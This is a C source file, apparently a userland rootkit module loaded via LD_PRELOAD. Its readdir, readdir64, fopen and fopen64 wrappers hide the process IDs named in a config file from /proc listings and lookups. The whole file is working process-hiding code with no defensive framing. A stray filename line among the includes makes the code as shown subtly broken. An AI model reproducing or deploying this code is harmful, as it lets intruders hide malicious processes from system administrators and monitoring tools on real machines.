#define _GNU_SOURCE         /* Required for RTLD_NEXT */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dlfcn.h>          /* dlsym(), RTLD_NEXT               */
#include <dirent.h>         /* DIR, struct dirent, readdir()    */
#include <sys/types.h>
#include <unistd.h>
cloak_hook.c
#define MAX_HIDDEN      256
#define MAX_NAME_LEN    256
#define CONFIG_FILE     "config/cloaked.conf"
static int   hidden_pids[MAX_HIDDEN];
static char  hidden_names[MAX_HIDDEN][MAX_NAME_LEN];
static int   hidden_count = 0;
static int   initialized  = 0;
static void load_hidden_list(void) {
    FILE *fp;
    char  line[512];

    hidden_count = 0;
    initialized  = 1;

    fp = fopen(CONFIG_FILE, "r");
    if (!fp) return;  /* No config = nothing to hide */

    while (fgets(line, sizeof(line), fp) && hidden_count < MAX_HIDDEN) {
        if (line[0] == '#' || line[0] == '\n') continue;
        char *colon = strchr(line, ':');
        if (!colon) continue;
        *colon = '\0';
        int pid = atoi(line);
        if (pid <= 0) continue;
        hidden_pids[hidden_count] = pid;
        strncpy(hidden_names[hidden_count], colon + 1, MAX_NAME_LEN - 1);
        hidden_names[hidden_count][strcspn(hidden_names[hidden_count], "\n")] = '\0';
        hidden_count++;
    }

    fclose(fp);
}
static int is_hidden_pid(const char *name) {
    int i;

    if (!initialized) load_hidden_list();

    /* Only consider purely numeric names (these are /proc/<pid> directories) */
    for (i = 0; name[i]; i++) {
        if (name[i] < '0' || name[i] > '9') return 0;
    }

    int pid = atoi(name);
    if (pid <= 0) return 0;

    for (i = 0; i < hidden_count; i++) {
        if (hidden_pids[i] == pid) return 1;
    }

    return 0;
}

static int is_hidden_path(const char *path) {
    int i;
    char pid_buf[32];

    if (!initialized) load_hidden_list();
    if (!path) return 0;
    if (strncmp(path, "/proc/", 6) != 0) return 0;
    const char *pid_start = path + 6;
    const char *slash     = strchr(pid_start, '/');

    int len = slash ? (int)(slash - pid_start) : (int)strlen(pid_start);
    if (len <= 0 || len >= (int)sizeof(pid_buf)) return 0;

    strncpy(pid_buf, pid_start, len);
    pid_buf[len] = '\0';

    int pid = atoi(pid_buf);
    if (pid <= 0) return 0;

    for (i = 0; i < hidden_count; i++) {
        if (hidden_pids[i] == pid) return 1;
    }

    return 0;
}

struct dirent *readdir(DIR *dirp) {
    /* Get the real readdir from libc via RTLD_NEXT */
    static struct dirent *(*real_readdir)(DIR *) = NULL;
    if (!real_readdir) {
        real_readdir = (struct dirent *(*)(DIR *))dlsym(RTLD_NEXT, "readdir");
    }

    struct dirent *entry;

    /* Keep looping until we find a non-hidden entry (or run out) */
    while ((entry = real_readdir(dirp)) != NULL) {
        if (!is_hidden_pid(entry->d_name)) {
            return entry;   /* This entry is safe to return */
        }
        /* Entry is for a hidden PID - skip it and try the next one */
    }

    return NULL;  /* End of directory */
}

struct dirent64 *readdir64(DIR *dirp) {
    static struct dirent64 *(*real_readdir64)(DIR *) = NULL;
    if (!real_readdir64) {
        real_readdir64 = (struct dirent64 *(*)(DIR *))dlsym(RTLD_NEXT, "readdir64");
    }

    struct dirent64 *entry;

    while ((entry = real_readdir64(dirp)) != NULL) {
        if (!is_hidden_pid(entry->d_name)) {
            return entry;
        }
    }

    return NULL;
}

FILE *fopen(const char *path, const char *mode) {
    static FILE *(*real_fopen)(const char *, const char *) = NULL;
    if (!real_fopen) {
        real_fopen = (FILE *(*)(const char *, const char *))dlsym(RTLD_NEXT, "fopen");
    }

    if (is_hidden_path(path)) {
        return NULL;  /* Pretend the file doesn't exist */
    }

    return real_fopen(path, mode);
}

FILE *fopen64(const char *path, const char *mode) {
    static FILE *(*real_fopen64)(const char *, const char *) = NULL;
    if (!real_fopen64) {
        real_fopen64 = (FILE *(*)(const char *, const char *))dlsym(RTLD_NEXT, "fopen64");
    }

    if (is_hidden_path(path)) {
        return NULL;
    }

    return real_fopen64(path, mode);
}

__attribute__((constructor))
static void hook_init(void) {
    load_hidden_list();
}


